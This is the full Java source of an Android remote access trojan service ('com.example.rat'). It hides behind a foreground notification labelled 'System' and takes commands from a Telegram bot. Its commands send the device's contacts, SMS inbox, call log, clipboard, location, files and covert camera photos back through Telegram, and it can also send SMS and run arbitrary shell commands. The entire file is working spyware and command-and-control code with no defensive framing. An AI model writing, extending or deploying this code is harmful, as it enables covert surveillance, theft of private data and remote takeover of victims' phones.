package com.example.rat;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.database.Cursor;
import android.hardware.Camera;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.IBinder;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.telephony.SmsManager;
import android.util.Base64;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.Arrays;
import java.util.Date;
import java.util.List;

public class ControlService extends Service {

    private static final String TG = "https://api.telegram.org/bot";

    private String botToken;
    private String adminChat;
    private String deviceId;
    private long lastUpdateId = 0;
    private volatile boolean running = true;
    private volatile Location lastLocation = null;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        SharedPreferences prefs = getSharedPreferences("rat", MODE_PRIVATE);
        botToken = prefs.getString("token", "");
        adminChat = prefs.getString("chat", "");
        lastUpdateId = prefs.getLong("offset", 0);
        if (botToken.isEmpty() || adminChat.isEmpty()) {
            stopSelf();
            return START_NOT_STICKY;
        }
        deviceId = Settings.Secure.getString(getContentResolver(),
            Settings.Secure.ANDROID_ID);
        if (deviceId == null) deviceId = "unknown_" + System.currentTimeMillis();

        // Foreground notification
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel(
                "main", "System", NotificationManager.IMPORTANCE_LOW);
            nm.createNotificationChannel(ch);
        }
        Notification.Builder nb = Build.VERSION.SDK_INT >= 26
            ? new Notification.Builder(this, "main")
            : new Notification.Builder(this);
        nb.setSmallIcon(android.R.drawable.ic_menu_manage)
          .setContentTitle("System")
          .setContentText("Service running")
          .setOngoing(true);
        if (Build.VERSION.SDK_INT >= 29) {
            startForeground(1, nb.build(), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(1, nb.build());
        }

        new Thread(this::loop).start();
        return START_STICKY;
    }

    private void loop() {
        // Отправить "я онлайн" один раз при старте
        try {
            sendMessage("online: " + deviceId
                + "\nmodel=" + Build.MODEL
                + "\nandroid=" + Build.VERSION.RELEASE);
        } catch (Exception ignored) {}

        while (running) {
            try {
                pollAndProcess();
                Thread.sleep(1500);
            } catch (Exception e) {
                try { Thread.sleep(5000); } catch (Exception ignored) {}
            }
        }
    }

    private void pollAndProcess() throws Exception {
        String url = TG + botToken + "/getUpdates?timeout=25&offset=" + lastUpdateId;
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setConnectTimeout(15000);
        c.setReadTimeout(35000);
        BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream()));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        String body = sb.toString();

        JSONObject root = new JSONObject(body);
        if (!root.optBoolean("ok", false)) return;
        JSONArray updates = root.optJSONArray("result");
        if (updates == null) return;

        for (int i = 0; i < updates.length(); i++) {
            JSONObject upd = updates.getJSONObject(i);
            long uid = upd.getLong("update_id");
            if (uid >= lastUpdateId) lastUpdateId = uid + 1;

            JSONObject msg = upd.optJSONObject("message");
            if (msg == null) continue;

            JSONObject chat = msg.optJSONObject("chat");
            if (chat == null) continue;
            String chatId = chat.optString("id", "");
            if (!chatId.equals(adminChat)) continue;

            String text = msg.optString("text", "").trim();
            String prefix = "#" + deviceId;
            if (!text.startsWith(prefix)) continue;

            String rest = text.substring(prefix.length()).trim();
            if (rest.isEmpty()) continue;
            String[] parts = rest.split("\\s+", 2);
            String cmd = parts[0];
            String arg = parts.length > 1 ? parts[1] : "";

            String result = exec(cmd, arg);
            sendMessage("[" + deviceId + "] " + result);
        }
        // Сохраняем offset
        SharedPreferences.Editor e = getSharedPreferences("rat", MODE_PRIVATE).edit();
        e.putLong("offset", lastUpdateId);
        e.apply();
    }

    private void sendMessage(String text) throws Exception {
        if (text.length() > 4000) text = text.substring(0, 4000) + "...";
        URL u = new URL(TG + botToken + "/sendMessage");
        HttpURLConnection c = (HttpURLConnection) u.openConnection();
        c.setConnectTimeout(15000);
        c.setReadTimeout(15000);
        c.setDoOutput(true);
        c.setRequestMethod("POST");
        c.setRequestProperty("Content-Type", "application/json");
        JSONObject j = new JSONObject();
        j.put("chat_id", adminChat);
        j.put("text", text);
        OutputStream os = c.getOutputStream();
        os.write(j.toString().getBytes("UTF-8"));
        os.close();
        c.getInputStream().close();
    }

    private String exec(String cmd, String arg) {
        try {
            switch (cmd) {
                case "ping":     return "pong";
                case "device":   return getDeviceInfo();
                case "location": return getLocation();
                case "contacts": return getContacts();
                case "sms":      return getSms();
                case "calllog":  return getCallLog();
                case "files":    return listFiles(arg.isEmpty() ? "/sdcard" : arg);
                case "download": return downloadFile(arg);
                case "shell":    return shell(arg);
                case "apps":     return getInstalledApps();
                case "sms_send": return sendSms(arg);
                case "photo":    return takePhoto();
                case "clipboard": return getClipboard();
                default: return "unknown:" + cmd;
            }
        } catch (Exception e) {
            return "ERR:" + e.getMessage();
        }
    }

    private String getDeviceInfo() {
        StringBuilder sb = new StringBuilder();
        sb.append("id=").append(deviceId).append("\n");
        sb.append("model=").append(Build.MODEL).append("\n");
        sb.append("manufacturer=").append(Build.MANUFACTURER).append("\n");
        sb.append("brand=").append(Build.BRAND).append("\n");
        sb.append("android=").append(Build.VERSION.RELEASE).append("\n");
        sb.append("sdk=").append(Build.VERSION.SDK_INT).append("\n");
        try { sb.append("serial=").append(Build.getSerial()).append("\n"); }
        catch (Exception ignored) {}
        return sb.toString();
    }

    private String getLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location l = null;
            try { l = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER); } catch (Exception ignored) {}
            if (l == null) try { l = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER); } catch (Exception ignored) {}
            if (l == null) {
                for (String prov : new String[]{LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER}) {
                    try {
                        lm.requestSingleUpdate(prov, new LocationListener() {
                            public void onLocationChanged(Location location) { lastLocation = location; }
                            public void onStatusChanged(String p, int s, Bundle b) {}
                            public void onProviderEnabled(String p) {}
                            public void onProviderDisabled(String p) {}
                        }, null);
                    } catch (Exception ignored) {}
                }
                Thread.sleep(3000);
                l = lastLocation;
            }
            if (l == null) return "no_location_yet";
            return "lat=" + l.getLatitude() + " lon=" + l.getLongitude()
                + " acc=" + l.getAccuracy();
        } catch (Exception e) {
            return "loc_err:" + e.getMessage();
        }
    }

    private String getContacts() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (c != null) {
            int limit = 0;
            while (c.moveToNext() && limit++ < 300) {
                String n = c.getString(c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                String p = c.getString(c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER));
                sb.append(n).append(": ").append(p).append("\n");
            }
            c.close();
        }
        return sb.length() == 0 ? "empty" : sb.toString();
    }

    private String getSms() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(
            Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
        if (c != null) {
            int limit = 0;
            while (c.moveToNext() && limit++ < 50) {
                String a = c.getString(c.getColumnIndexOrThrow("address"));
                String b = c.getString(c.getColumnIndexOrThrow("body"));
                long d = c.getLong(c.getColumnIndexOrThrow("date"));
                sb.append(new Date(d)).append(" | ").append(a).append(" | ").append(b).append("\n");
            }
            c.close();
        }
        return sb.length() == 0 ? "empty" : sb.toString();
    }

    private String getCallLog() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(
            CallLog.Calls.CONTENT_URI, null, null, null, "date DESC");
        if (c != null) {
            int limit = 0;
            while (c.moveToNext() && limit++ < 50) {
                String n = c.getString(c.getColumnIndex(CallLog.Calls.NUMBER));
                String t = c.getString(c.getColumnIndex(CallLog.Calls.TYPE));
                long d = c.getLong(c.getColumnIndex(CallLog.Calls.DATE));
                long dur = c.getLong(c.getColumnIndex(CallLog.Calls.DURATION));
                sb.append(new Date(d)).append(" | ").append(n)
                  .append(" | type=").append(t).append(" | dur=").append(dur).append("\n");
            }
            c.close();
        }
        return sb.length() == 0 ? "empty" : sb.toString();
    }

    private String listFiles(String path) {
        File f = new File(path);
        if (!f.exists()) return "not found: " + path;
        StringBuilder sb = new StringBuilder();
        File[] files = f.listFiles();
        if (files == null) return "empty";
        Arrays.sort(files, (a, b) -> a.getName().compareToIgnoreCase(b.getName()));
        int limit = 0;
        for (File x : files) {
            if (limit++ > 100) { sb.append("...\n"); break; }
            sb.append(x.isDirectory() ? "D " : "F ")
              .append(x.getAbsolutePath())
              .append(" ").append(x.length()).append("\n");
        }
        return sb.toString();
    }

    private String downloadFile(String path) throws Exception {
        File f = new File(path);
        if (!f.exists() || f.isDirectory()) return "err: not a file";
        FileInputStream fis = new FileInputStream(f);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = fis.read(buf)) > 0) bos.write(buf, 0, n);
        fis.close();
        byte[] data = bos.toByteArray();
        if (data.length > 45 * 1024) return "too_big: " + data.length + " bytes (limit 45KB)";
        return "FILE:" + path + "\n" + Base64.encodeToString(data, Base64.NO_WRAP);
    }

    private String shell(String cmd) throws Exception {
        Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
        BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
        BufferedReader er = new BufferedReader(new InputStreamReader(p.getErrorStream()));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line).append("\n");
        while ((line = er.readLine()) != null) sb.append(line).append("\n");
        p.waitFor();
        String out = sb.toString();
        if (out.length() > 3500) out = out.substring(0, 3500) + "...";
        return out.isEmpty() ? "(no output)" : out;
    }

    private String getInstalledApps() {
        StringBuilder sb = new StringBuilder();
        PackageManager pm = getPackageManager();
        List<ApplicationInfo> apps = pm.getInstalledApplications(PackageManager.GET_META_DATA);
        for (ApplicationInfo a : apps) {
            sb.append(a.packageName).append(" | ")
              .append(pm.getApplicationLabel(a)).append("\n");
        }
        return sb.toString();
    }

    private String sendSms(String arg) {
        try {
            JSONObject j = new JSONObject(arg);
            String to = j.getString("to");
            String body = j.getString("body");
            SmsManager sm = SmsManager.getDefault();
            sm.sendTextMessage(to, null, body, null, null);
            return "sent to " + to;
        } catch (Exception e) {
            return "sms_err:" + e.getMessage();
        }
    }

    @SuppressWarnings("deprecation")
    private String takePhoto() {
        Camera cam = null;
        try {
            cam = Camera.open(0);
            if (cam == null) return "no_camera";
            final File out = new File(getExternalFilesDir(null),
                "shot_" + System.currentTimeMillis() + ".jpg");
            cam.takePicture(null, null, new Camera.PictureCallback() {
                public void onPictureTaken(byte[] data, Camera camera) {
                    try {
                        FileOutputStream fos = new FileOutputStream(out);
                        fos.write(data);
                        fos.close();
                    } catch (Exception ignored) {}
                    camera.release();
                }
            });
            Thread.sleep(2500);
            if (!out.exists()) return "no_photo";
            FileInputStream fis = new FileInputStream(out);
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = fis.read(buf)) > 0) bos.write(buf, 0, n);
            fis.close();
            return "PHOTO:" + Base64.encodeToString(bos.toByteArray(), Base64.NO_WRAP);
        } catch (Exception e) {
            if (cam != null) try { cam.release(); } catch (Exception ignored) {}
            return "photo_err:" + e.getMessage();
        }
    }

    private String getClipboard() {
        try {
            android.content.ClipboardManager cm =
                (android.content.ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            CharSequence t = cm.getPrimaryClip() != null && cm.getPrimaryClip().getItemCount() > 0
                ? cm.getPrimaryClip().getItemAt(0).coerceToText(this)
                : "";
            return t.toString();
        } catch (Exception e) {
            return "clip_err:" + e.getMessage();
        }
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public void onDestroy() {
        running = false;
        super.onDestroy();
    }
}
